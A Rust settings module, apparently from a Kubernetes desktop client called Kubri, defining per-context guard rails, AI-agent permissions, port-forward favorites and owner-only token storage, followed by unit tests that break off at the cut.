//! Kubri's own settings: names, colors and guard rails per context, and preferences.
//!
//! They live in `settings.json` in Kubri's config folder, next to the k9s one
//! (`$KUBRI_CONFIG_DIR`, or `kubri` in `$XDG_CONFIG_HOME` or the system's config folder).
//! Nothing is ever written into the kubeconfig.

use std::collections::BTreeMap;
use std::path::{Path, PathBuf};

use serde::{Deserialize, Serialize};

use crate::{Error, Kubri, Result, SettingsFile, TerminalSettings};

/// What Kubri remembers about one context.
#[expect(
    clippy::struct_excessive_bools,
    reason = "independent switches, one per setting"
)]
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize, ts_rs::TS)]
#[serde(rename_all = "camelCase", default)]
#[ts(export)]
pub struct ContextSettings {
    /// Shown instead of the context's name when set.
    pub display_name: String,
    /// A label such as `Staging`, shown beside the name.
    pub label: String,
    /// The accent color, as `#rrggbb`; empty for none.
    pub color: String,
    /// Destructive actions ask to type the object's name, and a red stripe and a badge say where you are.
    pub production: bool,
    /// Namespaces treated like a production context, in a context that is not one: typed names
    /// before destructive actions, a red marker, and no changes by AI agents. Each is a name or a
    /// pattern where `*` stands for any text, like `*-prod`.
    pub production_namespaces: Vec<String>,
    /// Namespaces treated the same by their labels: each entry a selector such as
    /// `env=production` (`key=value`, `key!=value`, `key` or `!key`, joined by commas to need all).
    pub production_labels: Vec<String>,
    /// Kubri never changes this cluster until this is turned off again.
    pub read_only: bool,
    /// Starts read-only; unlocking lasts 15 minutes at a time.
    pub locked: bool,
    /// The namespace to show after connecting; empty for all namespaces.
    pub namespace: String,
    /// The only namespaces to show; empty for all. Lists across namespaces cover these, one
    /// watch each, which also suits users who may not list everywhere.
    pub namespaces: Vec<String>,
    /// Namespaces to show by label, like `team=shop`, when `namespaces` is empty.
    pub namespace_selector: String,
    /// The Clusters page checks this context only when asked, as for a cluster behind a VPN or
    /// a sign-in that should not start on its own.
    pub manual_check: bool,
    /// AI agents connected over MCP may change this context, each change confirmed in Kubri.
    /// Production contexts never allow it.
    pub agent_writes: bool,
    /// Port-forwards kept to start with one click, some of them whenever Kubri connects.
    pub forwards: Vec<FavoriteForward>,
    /// Where Prometheus, Grafana and Loki are, when not found on their own.
    pub integrations: crate::IntegrationSettings,
    /// The API server these settings were made for, noted by Kubri, so they stay with that
    /// cluster when its context gets another name (see `follow.rs`).
    #[serde(skip_serializing_if = "String::is_empty")]
    #[ts(as = "Option<String>", optional)]
    pub server: String,
    /// The context's name in its kubeconfig file, noted with `server`.
    #[serde(skip_serializing_if = "String::is_empty")]
    #[ts(as = "Option<String>", optional)]
    pub name_in_file: String,
}

/// A port-forward kept to start again on the same local port, with one click or whenever Kubri
/// connects to its context.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize, ts_rs::TS)]
#[serde(rename_all = "camelCase")]
#[ts(export)]
pub struct FavoriteForward {
    /// A pod, Service or workload; the context comes from where the favorite is kept.
    pub target: crate::ObjectRef,
    /// A name chosen for it, shown instead of the target's; empty for none.
    #[serde(default)]
    pub name: String,
    pub remote_port: u16,
    pub local_port: u16,
    /// Where to listen; empty for 127.0.0.1.
    #[serde(default)]
    pub address: String,
    /// Starts whenever Kubri connects to the context. Favorites kept before this choice existed
    /// did, so a missing value means yes.
    #[serde(default = "yes")]
    pub start_on_connect: bool,
    /// How to reach it, such as `https` or `postgres`; empty to tell from the port.
    #[serde(default, skip_serializing_if = "String::is_empty")]
    #[ts(as = "Option<String>", optional)]
    pub scheme: String,
    /// A path to open after the address, such as `/admin`; empty for none.
    #[serde(default, skip_serializing_if = "String::is_empty")]
    #[ts(as = "Option<String>", optional)]
    pub path: String,
    /// The stack it belongs to, such as `Checkout flow`, to start and share with the others in
    /// it; empty for none, which groups it by its namespace.
    #[serde(default, skip_serializing_if = "String::is_empty")]
    #[ts(as = "Option<String>", optional)]
    pub group: String,
    /// The start of the names of its environment variables, like `ORDERS` for `ORDERS_URL`;
    /// empty for one made from the target's name.
    #[serde(default, skip_serializing_if = "String::is_empty")]
    #[ts(as = "Option<String>", optional)]
    pub env: String,
}

fn yes() -> bool {
    true
}

impl FavoriteForward {
    /// Whether `forward` is this favorite running.
    pub fn matches(&self, forward: &crate::PortForwardInfo) -> bool {
        forward.target.resource == self.target.resource
            && forward.target.namespace == self.target.namespace
            && forward.target.name == self.target.name
            && forward.remote_port == self.remote_port
            && forward.local_port == self.local_port
    }
}

impl ContextSettings {
    /// The name or pattern in [`Self::production_namespaces`] that marks `namespace`, its own
    /// name first.
    pub fn production_by_name(&self, namespace: &str) -> Option<&str> {
        let names = &self.production_namespaces;
        names
            .iter()
            .find(|p| *p == namespace)
            .or_else(|| {
                names
                    .iter()
                    .find(|p| p.contains('*') && name_matches(p, namespace))
            })
            .map(String::as_str)
    }

    /// The selector in [`Self::production_labels`] that a namespace with `labels` matches. Labels
    /// that could not be read match the first one: better a namespace too careful than one
    /// that lets an agent change production.
    pub fn production_by_labels(&self, labels: Option<&BTreeMap<String, String>>) -> Option<&str> {
        self.production_labels
            .iter()
            .find(|selector| labels.is_none_or(|labels| labels_match(selector, labels)))
            .map(String::as_str)
    }

    /// Whether these are the defaults, whichever cluster they were made for.
    pub(crate) fn is_default(&self) -> bool {
        self == &Self {
            server: self.server.clone(),
            name_in_file: self.name_in_file.clone(),
            ..Self::default()
        }
    }

    /// Trims what was typed and refuses colors the UI could not use.
    fn normalized(mut self) -> Result<Self> {
        self.display_name = self.display_name.trim().to_owned();
        self.label = self.label.trim().to_owned();
        self.namespace = self.namespace.trim().to_owned();
        for forward in &mut self.forwards {
            forward.group = forward.group.trim().to_owned();
            forward.env = forward.env.trim().to_owned();
            forward.address = forward.address.trim().to_owned();
            if !forward.address.is_empty() {
                crate::portforward::validate_address(Some(&forward.address))?;
            }
        }
        let mut production = Vec::new();
        for ns in std::mem::take(&mut self.production_namespaces) {
            let ns = ns.trim().to_owned();
            if !ns.is_empty() && !production.contains(&ns) {
                production.push(ns);
            }
        }
        production.sort();
        self.production_namespaces = production;
        let mut labels = Vec::new();
        for selector in std::mem::take(&mut self.production_labels) {
            let Some(requirements) = parse_selector(&selector) else {
                return Err(Error::Unsupported(format!(
                    "the label rule `{}` is not of the form key=value, key!=value, key or !key",
                    selector.trim()
                )));
            };
            let selector = requirements
                .iter()
                .map(Requirement::to_string)
                .collect::<Vec<_>>()
                .join(",");
            if !requirements.is_empty() && !labels.contains(&selector) {
                labels.push(selector);
            }
        }
        self.production_labels = labels;
        for forward in &mut self.forwards {
            forward.scheme = forward.scheme.trim().to_ascii_lowercase();
            forward.path = forward.path.trim().to_owned();
        }
        self.color = self.color.trim().to_ascii_lowercase();
        self.integrations = self.integrations.normalized()?;
        let hex = self.color.strip_prefix('#').unwrap_or("");
        if !self.color.is_empty() && (hex.len() != 6 || !hex.chars().all(|c| c.is_ascii_hexdigit())) {
            return Err(Error::Unsupported(format!(
                "the color `{}` is not of the form #rrggbb",
                self.color
            )));
        }
        Ok(self)
    }
}

/// Whether `name` matches `pattern`, where `*` stands for any text, also none.
pub fn name_matches(pattern: &str, name: &str) -> bool {
    let mut parts = pattern.split('*');
    let first = parts.next().unwrap_or_default();
    let Some(mut rest) = name.strip_prefix(first) else {
        return false;
    };
    let mut parts: Vec<&str> = parts.collect();
    let Some(last) = parts.pop() else {
        return rest.is_empty();
    };
    for part in parts {
        match rest.find(part) {
            Some(at) => rest = &rest[at + part.len()..],
            None => return false,
        }
    }
    rest.len() >= last.len() && rest.ends_with(last)
}

/// One part of a label selector.
#[derive(Debug, PartialEq, Eq)]
enum Requirement<'a> {
    Equals(&'a str, &'a str),
    Differs(&'a str, &'a str),
    Exists(&'a str),
    Missing(&'a str),
}

impl std::fmt::Display for Requirement<'_> {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Self::Equals(key, value) => write!(f, "{key}={value}"),
            Self::Differs(key, value) => write!(f, "{key}!={value}"),
            Self::Exists(key) => write!(f, "{key}"),
            Self::Missing(key) => write!(f, "!{key}"),
        }
    }
}

/// The parts of a selector such as `env=production,!canary`; None when one is not of a form
/// Kubri matches.
fn parse_selector(selector: &str) -> Option<Vec<Requirement<'_>>> {
    let mut out = Vec::new();
    for part in selector.split(',').map(str::trim).filter(|p| !p.is_empty()) {
        out.push(if let Some((k, v)) = part.split_once("!=") {
            Requirement::Differs(label_key(k)?, label_value(v)?)
        } else if let Some((k, v)) = part.split_once("==").or_else(|| part.split_once('=')) {
            Requirement::Equals(label_key(k)?, label_value(v)?)
        } else if let Some(k) = part.strip_prefix('!') {
            Requirement::Missing(label_key(k)?)
        } else {
            Requirement::Exists(label_key(part)?)
        });
    }
    Some(out)
}

fn label_key(key: &str) -> Option<&str> {
    let key = key.trim();
    let ok = !key.is_empty()
        && key
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || "-_./".contains(c));
    ok.then_some(key)
}

fn label_value(value: &str) -> Option<&str> {
    let value = value.trim();
    value
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || "-_.".contains(c))
        .then_some(value)
}

/// Whether `labels` meet every part of `selector`; never for a selector Kubri cannot read.
pub fn labels_match(selector: &str, labels: &BTreeMap<String, String>) -> bool {
    match parse_selector(selector) {
        Some(requirements) if !requirements.is_empty() => requirements.iter().all(|r| match r {
            Requirement::Equals(k, v) => labels.get(*k).is_some_and(|l| l == v),
            Requirement::Differs(k, v) => labels.get(*k).is_none_or(|l| l != v),
            Requirement::Exists(k) => labels.contains_key(*k),
            Requirement::Missing(k) => !labels.contains_key(*k),
        }),
        _ => false,
    }
}

/// How a list shows one kind: which columns, in which order, and extra JSONPath columns.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize, ts_rs::TS)]
#[serde(rename_all = "camelCase", default)]
#[ts(export)]
pub struct ColumnSettings {
    /// Columns not shown, by name.
    pub hidden: Vec<String>,
    /// Columns of the wide view shown without it.
    pub shown: Vec<String>,
    /// Column names in the order to show them; columns not named follow in their own order.
    pub order: Vec<String>,
    /// Extra columns read from each object, like `kubectl get -o custom-columns`.
    pub custom: Vec<CustomColumn>,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize, ts_rs::TS)]
#[serde(rename_all = "camelCase", default)]
#[ts(export)]
pub struct CustomColumn {
    pub name: String,
    /// A JSONPath such as `.spec.nodeName` or `.spec.containers[*].image`.
    pub path: String,
}

impl ColumnSettings {
    fn is_default(&self) -> bool {
        self == &Self::default()
    }

    /// Trims names and checks every path, so a list never starts with one it cannot read.
    fn normalized(mut self) -> Result<Self> {
        for column in &mut self.custom {
            column.name = column.name.trim().to_owned();
            column.path = column.path.trim().to_owned();
            if column.name.is_empty() {
                column.name = column.path.clone();
            }
            crate::jsonpath::JsonPath::parse(&column.path).map_err(Error::Unsupported)?;
        }
        let mut seen = std::collections::HashSet::new();
        if let Some(twice) = self.custom.iter().find(|c| !seen.insert(c.path.clone())) {
            return Err(Error::Unsupported(format!(
                "the column {} is there twice",
                twice.path
            )));
        }
        Ok(self)
    }
}

/// Which actions show a server-side dry-run diff before they run. YAML edits always do.
#[expect(clippy::struct_excessive_bools, reason = "one switch per action")]
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize, ts_rs::TS)]
#[serde(rename_all = "camelCase", default)]
#[ts(export)]
pub struct DiffSettings {
    pub scale: bool,
    pub restart: bool,
    pub image: bool,
    pub labels: bool,
}

impl Default for DiffSettings {
    fn default() -> Self {
        Self {
            scale: false,
            restart: false,
            image: true,
            labels: true,
        }
    }
}

/// What AI agents connected to Kubri's MCP server may do.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize, ts_rs::TS)]
#[serde(rename_all = "camelCase", default)]
#[ts(export)]
pub struct AgentSettings {
    /// Serve MCP over HTTP on localhost, from the running app; on unless turned off. Over stdio
    /// it is always there.
    pub http: bool,
    /// The port of that endpoint in the desktop app; the web server uses its own port.
    pub port: u16,
    /// Agents may read the values of Secrets; otherwise they see only the keys.
    pub secrets: bool,
}

impl Default for AgentSettings {
    fn default() -> Self {
        Self {
            http: true,
            port: 7879,
            secrets: false,
        }
    }
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize, ts_rs::TS)]
#[serde(rename_all = "camelCase", default)]
#[ts(export)]
pub struct Settings {
    /// Per context, by the context's name.
    pub contexts: BTreeMap<String, ContextSettings>,
    pub diff: DiffSettings,
    pub agents: AgentSettings,
    pub explain: crate::ExplainSettings,
    pub debug: crate::DebugSettings,
    /// Per kind, by `group/Kind` (`/Pod` for the core group).
    pub columns: BTreeMap<String, ColumnSettings>,
    /// Searches kept in the sidebar, in their order.
    pub searches: Vec<SavedSearch>,
    /// What the change history records and keeps.
    pub history: crate::HistorySettings,
    /// How Kubri keeps connections to contexts.
    pub connections: ConnectionSettings,
    /// The local terminal's shell, folder and font.
    pub terminal: crate::TerminalSettings,
    /// Label names for logs and Grafana dashboards, kept once and picked per context on the
    /// integrations page.
    pub label_templates: Vec<LabelTemplate>,
    /// Features that are still new, each off until the user turns it on.
    pub experimental: ExperimentalSettings,
}

/// Features that are still new. Each is off until the user turns it on in the settings.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize, ts_rs::TS)]
#[serde(rename_all = "camelCase", default)]
#[ts(export)]
pub struct ExperimentalSettings {
    /// Remote access may publish Kubri on the internet, as Tailscale Funnel does, for a phone
    /// without the provider's app. Without it, only the user's own devices reach Kubri.
    pub public_remote_access: bool,
}

/// The label names a log collector, and the variables Grafana dashboards, use for the namespace,
/// pod and container, where they are not `namespace`, `pod` and `container`, such as
/// `exported_namespace`. Empty keeps the usual.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize, ts_rs::TS)]
#[serde(rename_all = "camelCase", default)]
#[ts(export)]
pub struct LabelTemplate {
    pub name: String,
    pub namespace: String,
    pub pod: String,
    pub container: String,
}

impl LabelTemplate {
    /// Trimmed, with a name, and only label names Loki and Prometheus take.
    pub(crate) fn normalized(mut self) -> Result<Self> {
        self.name = self.name.trim().to_owned();
        if self.name.is_empty() {
            return Err(Error::Unsupported("a label template needs a name".into()));
        }
        for label in [&mut self.namespace, &mut self.pod, &mut self.container] {
            *label = label.trim().to_owned();
            let mut chars = label.chars();
            let valid = chars.next().is_none_or(|c| c.is_ascii_alphabetic() || c == '_')
                && chars.all(|c| c.is_ascii_alphanumeric() || c == '_');
            if !valid {
                return Err(Error::Unsupported(format!(
                    "`{label}` is not a label name; use letters, digits and _, like exported_namespace"
                )));
            }
        }
        Ok(self)
    }
}

/// The most recent contexts kept connected when they are not the current one.
pub const MAX_KEEP_RECENT: u32 = 5;

/// How Kubri keeps connections to contexts.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize, ts_rs::TS)]
#[serde(rename_all = "camelCase", default)]
#[ts(export)]
pub struct ConnectionSettings {
    /// How many recently used contexts stay connected in the background, so switching back to
    /// one is instant. 0 turns it off; at most [`MAX_KEEP_RECENT`].
    pub keep_recent: u32,
}

impl Default for ConnectionSettings {
    fn default() -> Self {
        Self { keep_recent: 3 }
    }
}

/// A search kept in the sidebar.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize, ts_rs::TS)]
#[serde(rename_all = "camelCase", default)]
#[ts(export)]
pub struct SavedSearch {
    pub name: String,
    /// As typed in the search field, like `web kind:deploy,svc -l tier=front`.
    pub query: String,
}

/// What the UI gets in place of a stored Grafana token, and sends back to keep it.
pub const KEPT_TOKEN: &str = "(kept)";

impl Settings {
    /// These settings with secrets replaced by [`KEPT_TOKEN`], for the UI: on a Kubri shared by
    /// a team, everyone who signs in reads the settings.
    pub fn shown(mut self) -> Settings {
        for context in self.contexts.values_mut() {
            let token = &mut context.integrations.grafana_token;
            if !token.is_empty() {
                *token = KEPT_TOKEN.to_owned();
            }
        }
        self
    }

    pub fn context(&self, name: &str) -> ContextSettings {
        self.contexts.get(name).cloned().unwrap_or_default()
    }

    /// Sets how lists show a kind; the defaults remove its entry.
    pub(crate) fn set_columns(&mut self, kind: &str, columns: ColumnSettings) -> Result<()> {
        let columns = columns.normalized()?;
        if columns.is_default() {
            self.columns.remove(kind);
        } else {
            self.columns.insert(kind.to_owned(), columns);
        }
        Ok(())
    }

    /// Sets a context's settings; the defaults remove its entry.
    pub(crate) fn set_context(&mut self, name: &str, settings: ContextSettings) -> Result<()> {
        let settings = settings.normalized()?;
        if settings.is_default() {
            self.contexts.remove(name);
        } else {
            self.contexts.insert(name.to_owned(), settings);
        }
        Ok(())
    }
}

/// The settings file, or `None` where there is no config folder.
pub(crate) fn path() -> Option<PathBuf> {
    Some(dir()?.join("settings.json"))
}

/// Kubri's config folder: `$KUBRI_CONFIG_DIR`, or `kubri` in the system's config folder.
pub fn dir() -> Option<PathBuf> {
    let var = |name: &str| {
        std::env::var_os(name)
            .filter(|v| !v.is_empty())
            .map(PathBuf::from)
    };
    let dir = var("KUBRI_CONFIG_DIR").or_else(|| {
        var("XDG_CONFIG_HOME")
            .or_else(dirs::config_local_dir)
            .map(|d| d.join("kubri"))
    })?;
    Some(dir)
}

/// Reads the settings, with the Grafana tokens kept next to them; a missing file gives the
/// defaults, a broken one an error to show. A broken tokens file leaves the tokens out and comes
/// back as the second value: the settings still apply, but are not saved over it. A token an
/// older version kept in the settings file moves to the tokens file, and wins over the one
/// there, as only an older version writes it.
pub(crate) fn read(path: &Path) -> Result<(Settings, Option<String>), String> {
    let mut settings: Settings = match std::fs::read_to_string(path) {
        Ok(text) => serde_json::from_str(&text).map_err(|e| format!("{}: {e}", path.display()))?,
        Err(err) if err.kind() == std::io::ErrorKind::NotFound => Settings::default(),
        Err(err) => return Err(format!("{}: {err}", path.display())),
    };
    let inline = !tokens_of(&settings).is_empty();
    let tokens_path = tokens_path(path);
    let tokens: Result<BTreeMap<String, String>, String> = match std::fs::read_to_string(&tokens_path) {
        Ok(text) => serde_json::from_str(&text).map_err(|e| format!("{}: {e}", tokens_path.display())),
        Err(err) if err.kind() == std::io::ErrorKind::NotFound => Ok(BTreeMap::new()),
        Err(err) => Err(format!("{}: {err}", tokens_path.display())),
    };
    let tokens = match tokens {
        Ok(tokens) => tokens,
        Err(problem) => return Ok((settings, Some(problem))),
    };
    for (context, token) in tokens {
        let kept = &mut settings
            .contexts
            .entry(context)
            .or_default()
            .integrations
            .grafana_token;
        if kept.is_empty() {
            *kept = token;
        }
    }
    if inline && let Err(err) = write(path, &settings) {
        tracing::warn!("cannot move the Grafana tokens out of the settings file: {err}");
    }
    Ok((settings, None))
}

/// Where the Grafana tokens are kept, next to the settings file and readable only by their
/// owner, so the settings file holds no secret and can be shared or backed up as it is.
fn tokens_path(settings: &Path) -> PathBuf {
    settings.with_file_name("grafana-tokens.json")
}

fn tokens_of(settings: &Settings) -> BTreeMap<String, String> {
    settings
        .contexts
        .iter()
        .filter(|(_, c)| !c.integrations.grafana_token.is_empty())
        .map(|(name, c)| (name.clone(), c.integrations.grafana_token.clone()))
        .collect()
}

/// Writes the settings through a temporary file, so a crash never leaves half a file. The
/// Grafana tokens go to their own file first.
pub(crate) fn write(path: &Path, settings: &Settings) -> Result<()> {
    if let Some(dir) = path.parent() {
        std::fs::create_dir_all(dir)?;
    }
    let tokens = tokens_of(settings);
    let tokens_path = tokens_path(path);
    if tokens.is_empty() {
        match std::fs::remove_file(&tokens_path) {
            Err(err) if err.kind() != std::io::ErrorKind::NotFound => return Err(err.into()),
            _ => {}
        }
    } else {
        replace(&tokens_path, &serde_json::to_string_pretty(&tokens)?)?;
    }
    let mut without = settings.clone();
    for context in without.contexts.values_mut() {
        context.integrations.grafana_token.clear();
    }
    replace(path, &serde_json::to_string_pretty(&without)?)
}

/// Replaces `path` with `text` through a temporary file only its owner can read.
fn replace(path: &Path, text: &str) -> Result<()> {
    use std::io::Write;
    let temp = path.with_extension("json.tmp");
    let mut options = std::fs::OpenOptions::new();
    options.write(true).create(true).truncate(true);
    #[cfg(unix)]
    {
        use std::os::unix::fs::OpenOptionsExt;
        options.mode(0o600);
    }
    let mut file = options.open(&temp)?;
    #[cfg(unix)]
    {
        // A temporary file left from before keeps its mode on open.
        use std::os::unix::fs::PermissionsExt;
        file.set_permissions(std::fs::Permissions::from_mode(0o600))?;
    }
    file.write_all(text.as_bytes())?;
    file.write_all(b"\n")?;
    drop(file);
    std::fs::rename(&temp, path)?;
    Ok(())
}

impl Kubri {
    /// Reads the settings file again, as when another Kubri process changed it.
    pub fn reload_settings(&self) {
        let mut file = self.settings_file();
        let Some(path) = file.path.clone() else {
            return;
        };
        match read(&path) {
            Ok((settings, problem)) => {
                if let Some(problem) = &problem {
                    tracing::warn!("cannot read the Grafana tokens: {problem}");
                }
                file.settings = settings;
                file.error = problem;
            }
            Err(err) => {
                tracing::warn!("cannot read the settings: {err}");
                file.error = Some(err);
            }
        }
    }

    pub(crate) fn settings_file(&self) -> std::sync::RwLockWriteGuard<'_, SettingsFile> {
        self.settings.write().unwrap_or_else(|e| e.into_inner())
    }

    /// Kubri's own settings.
    /// Each context's settings are those made for the cluster it reaches now, as `follow.rs`
    /// finds them.
    pub fn settings(&self) -> Settings {
        let raw = self
            .settings
            .read()
            .unwrap_or_else(|e| e.into_inner())
            .settings
            .clone();
        crate::follow::resolve(&raw, &self.identities()).0
    }

    /// Why the settings file could not be read, if it could not.
    pub fn settings_error(&self) -> Option<String> {
        self.settings
            .read()
            .unwrap_or_else(|e| e.into_inner())
            .error
            .clone()
    }

    /// Changes the settings and saves them.
    pub(crate) fn update_settings(
        &self,
        change: impl FnOnce(&mut Settings) -> Result<()>,
    ) -> Result<Settings> {
        let mut file = self.settings_file();
        if let Some(err) = &file.error {
            return Err(Error::Unsupported(format!(
                "the settings file is broken, so Kubri does not overwrite it: {err}"
            )));
        }
        // The change is made to the settings as each context reads them, then kept under the
        // names the file uses, with the cluster each was made for.
        let identities = self.identities();
        let (mut settings, keys) = crate::follow::resolve(&file.settings, &identities);
        change(&mut settings)?;
        let kept = crate::follow::unresolve(&file.settings, &settings, &keys, &identities);
        if let Some(path) = &file.path {
            write(path, &kept)?;
        }
        file.settings = kept;
        Ok(settings)
    }

    /// The folder of the settings file, where keys are kept next to it; `None` when the
    /// settings are kept in memory only, as in tests.
    pub(crate) fn settings_dir(&self) -> Option<PathBuf> {
        let file = self.settings_file();
        file.path.as_deref()?.parent().map(Path::to_path_buf)
    }

    /// Sets what Kubri remembers about a context. Turning locking on ends an unlock.
    pub fn set_context_settings(&self, context: &str, mut value: ContextSettings) -> Result<Settings> {
        let old = self.settings().context(context);
        let lock = value.locked && !old.locked;
        // On a Kubri shared by a team, the server itself asks a tool given by URL, from its
        // own place in the network and for everyone: a member cannot name a new one.
        if self.act_as().is_some() {
            let (now, was) = (&value.integrations, &old.integrations);
            for (url, before) in [
                (&now.prometheus, &was.prometheus),
                (&now.grafana, &was.grafana),
                (&now.loki, &was.loki),
            ] {
                let url = url.trim().trim_end_matches('/');
                if url != before
                    && matches!(
                        crate::integrations::Endpoint::from_url(url),
                        Ok(crate::integrations::Endpoint::Url { .. })
                    )
                {
                    return Err(Error::Unsupported(crate::integrations::NO_TEAM_URL.into()));
                }
            }
        }
        let token = &mut value.integrations.grafana_token;
        if token == KEPT_TOKEN {
            // The token the UI never saw stays, but only for the Grafana it was given for: a
            // new address needs it typed again, so it cannot be sent somewhere else.
            let same = value.integrations.grafana.trim().trim_end_matches('/') == old.integrations.grafana;
            *token = if same {
                old.integrations.grafana_token.clone()
            } else {
                String::new()
            };
        }
        if self.act_as().is_some() && *token != old.integrations.grafana_token {
            return Err(Error::Unsupported(crate::integrations::NO_TEAM_TOKEN.into()));
        }
        let settings = self.update_settings(|s| s.set_context(context, value))?;
        if lock {
            self.unlocks_map().remove(context);
        }
        Ok(settings)
    }

    /// The settings as the UI gets them: secrets such as the Grafana token are left out.
    pub fn shown_settings(&self) -> Settings {
        let mut settings = self.settings().shown();
        settings.contexts.retain(|context, _| self.sees_context(context));
        settings
    }

    /// Sets what AI agents may do.
    pub fn set_agent_settings(&self, value: AgentSettings) -> Result<Settings> {
        self.update_settings(|s| {
            s.agents = value;
            Ok(())
        })
    }

    /// Sets how lists show a kind, by `group/Kind`.
    pub fn set_column_settings(&self, kind: &str, value: ColumnSettings) -> Result<Settings> {
        self.update_settings(|s| s.set_columns(kind, value))
    }

    /// Replaces the searches kept in the sidebar.
    pub fn set_saved_searches(&self, value: Vec<SavedSearch>) -> Result<Settings> {
        let value: Vec<SavedSearch> = value
            .into_iter()
            .filter(|s| !s.name.trim().is_empty() && !s.query.trim().is_empty())
            .collect();
        self.update_settings(|s| {
            s.searches = value;
            Ok(())
        })
    }

    /// Replaces the label templates for logs. A context that picks a template no longer there
    /// falls back to the usual names.
    pub fn set_label_templates(&self, value: Vec<LabelTemplate>) -> Result<Settings> {
        let value = value
            .into_iter()
            .map(LabelTemplate::normalized)
            .collect::<Result<Vec<_>>>()?;
        for (i, t) in value.iter().enumerate() {
            if value[..i].iter().any(|o| o.name == t.name) {
                return Err(Error::Unsupported(format!(
                    "two label templates are named {}",
                    t.name
                )));
            }
        }
        self.update_settings(|s| {
            s.label_templates = value;
            Ok(())
        })
    }

    /// Sets which actions show a dry-run diff.
    pub fn set_diff_settings(&self, value: DiffSettings) -> Result<Settings> {
        self.update_settings(|s| {
            s.diff = value;
            Ok(())
        })
    }

    /// Sets how many recent contexts stay connected; extra ones are dropped at once.
    pub async fn set_connection_settings(&self, value: ConnectionSettings) -> Result<Settings> {
        if value.keep_recent > MAX_KEEP_RECENT {
            return Err(Error::Unsupported(format!(
                "at most {} contexts can stay connected",
                MAX_KEEP_RECENT
            )));
        }
        let settings = self.update_settings(|s| {
            s.connections = value;
            Ok(())
        })?;
        self.prune_warm(&mut *self.warm.lock().await);
        Ok(settings)
    }

    /// Turns features that are still new on or off.
    pub fn set_experimental_settings(&self, value: ExperimentalSettings) -> Result<Settings> {
        self.update_settings(|s| {
            s.experimental = value;
            Ok(())
        })
    }

    /// Sets the local terminal's shell, folder and font.
    pub fn set_terminal_settings(&self, mut value: TerminalSettings) -> Result<Settings> {
        if !(8..=32).contains(&value.font_size) {
            return Err(Error::Unsupported("the font size must be from 8 to 32".into()));
        }
        value.font_family = value.font_family.trim().to_owned();
        if value.font_family.len() > 200 || value.font_family.contains(['{', '}', ';', '<', '>', '\\']) {
            return Err(Error::Unsupported(
                "the font must be names separated by commas, like MesloLGS NF".into(),
            ));
        }
        self.update_settings(|s| {
            s.terminal = value;
            Ok(())
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn defaults_leave_no_entry() {
        let mut settings = Settings::default();
        let prod = ContextSettings {
            production: true,
            color: " #D64545 ".into(),
            ..Default::default()
        };
        settings.set_context("prod", prod).unwrap();
        assert_eq!(settings.context("prod").color, "#d64545");
        settings.set_context("prod", ContextSettings::default()).unwrap();
        assert!(settings.contexts.is_empty());
    }

    #[test]
    fn patterns_match_names() {
        for (pattern, name, yes) in [
            ("*-prod", "shop-prod", true),
            ("*-prod", "shop-prod-2", false),
            ("prod-*", "prod-eu", true),
            ("prod-*", "prod-", true),
            ("*prod*", "payments-production", true),
            ("a*b*c", "abc", true),
            ("a*b*c", "acb", false),
            ("ab*ba", "aba", false),
            ("shop", "shop", true),
            ("shop", "shops", false),
            ("*", "anything", true),
        ] {
            assert_eq!(name_matches(pattern, name), yes, "{pattern} {name}");
        }
    }

    #[test]
    fn selectors_match_labels() {
        let labels: BTreeMap<String, String> = [
            ("env".into(), "production".into()),
            ("team".into(), "shop".into()),
        ]
        .into();
        for (selector, yes) in [
            ("env=production", true),
            ("env == production", true),
            ("env=staging", false),
            ("env!=staging", true),
            ("tier!=web", true),
            ("team", true),
            ("!team", false),
            ("!canary", true),
            ("env=production,team=web", false),
            ("env=production, team", true),
            ("env in (production)", false),
            ("", false),
        ] {
            assert_eq!(labels_match(selector, &labels), yes, "{selector}");
        }
    }

    #[test]
    fn production_rules_are_kept_tidy() {
        let mut settings = Settings::default();
        let rules = ContextSettings {
            production_namespaces: vec!["shop".into(), "*-prod".into()],
            production_labels: vec![" env = production ".into(), "env=production".into(), " ".into()],
            ..Default::default()
        };
        settings.set_context("dev", rules).unwrap();
        let dev = settings.context("dev");
        assert_eq!(dev.production_labels, ["env=production"]);
        assert_eq!(dev.production_by_name("shop"), Some("shop"));
        assert_eq!(dev.production_by_name("shop-prod"), Some("*-prod"));
        assert_eq!(dev.production_by_name("web"), None);
        let prod: BTreeMap<String, String> = [("env".into(), "production".into())].into();
        assert_eq!(dev.production_by_labels(Some(&prod)), Some("env=production"));
        assert_eq!(dev.production_by_labels(Some(&BTreeMap::new())), None);
        assert_eq!(dev.production_by_labels(None), Some("env=production"));
        let bad = ContextSettings {
            production_labels: vec!["env in (prod)".into()],
            ..Default::default()
        };
        let err = settings.set_context("dev", bad).unwrap_err().to_string();
        assert!(err.contains("env in (prod)"), "{err}");
    }

    #[test]
    fn bad_colors_are_refused() {
        let mut settings = Settings::default();
        for color in ["red", "#12345", "#12345g", "123456"] {
            let s = ContextSettings {
                color: color.into(),
                ..Default::default()
            };
            assert!(settings.set_context("x", s).is_err(), "{color}");
        }
    }

    #[test]
    fn team_members_keep_the_tool_urls_of_the_server() {
        let kubri = crate::Kubri::from_kubeconfig(Default::default());
        let member = kubri.for_person(crate::ActAs::Impersonate(crate::Person {
            name: "mallory".into(),
            groups: vec![],
        }));
        let with = |prometheus: &str, grafana: &str| ContextSettings {
            integrations: crate::IntegrationSettings {
                prometheus: prometheus.into(),
                grafana: grafana.into(),
                ..Default::default()
            },
            ..Default::default()
        };
        kubri
            .set_context_settings("prod", with("https://thanos.example.com", ""))
            .unwrap();
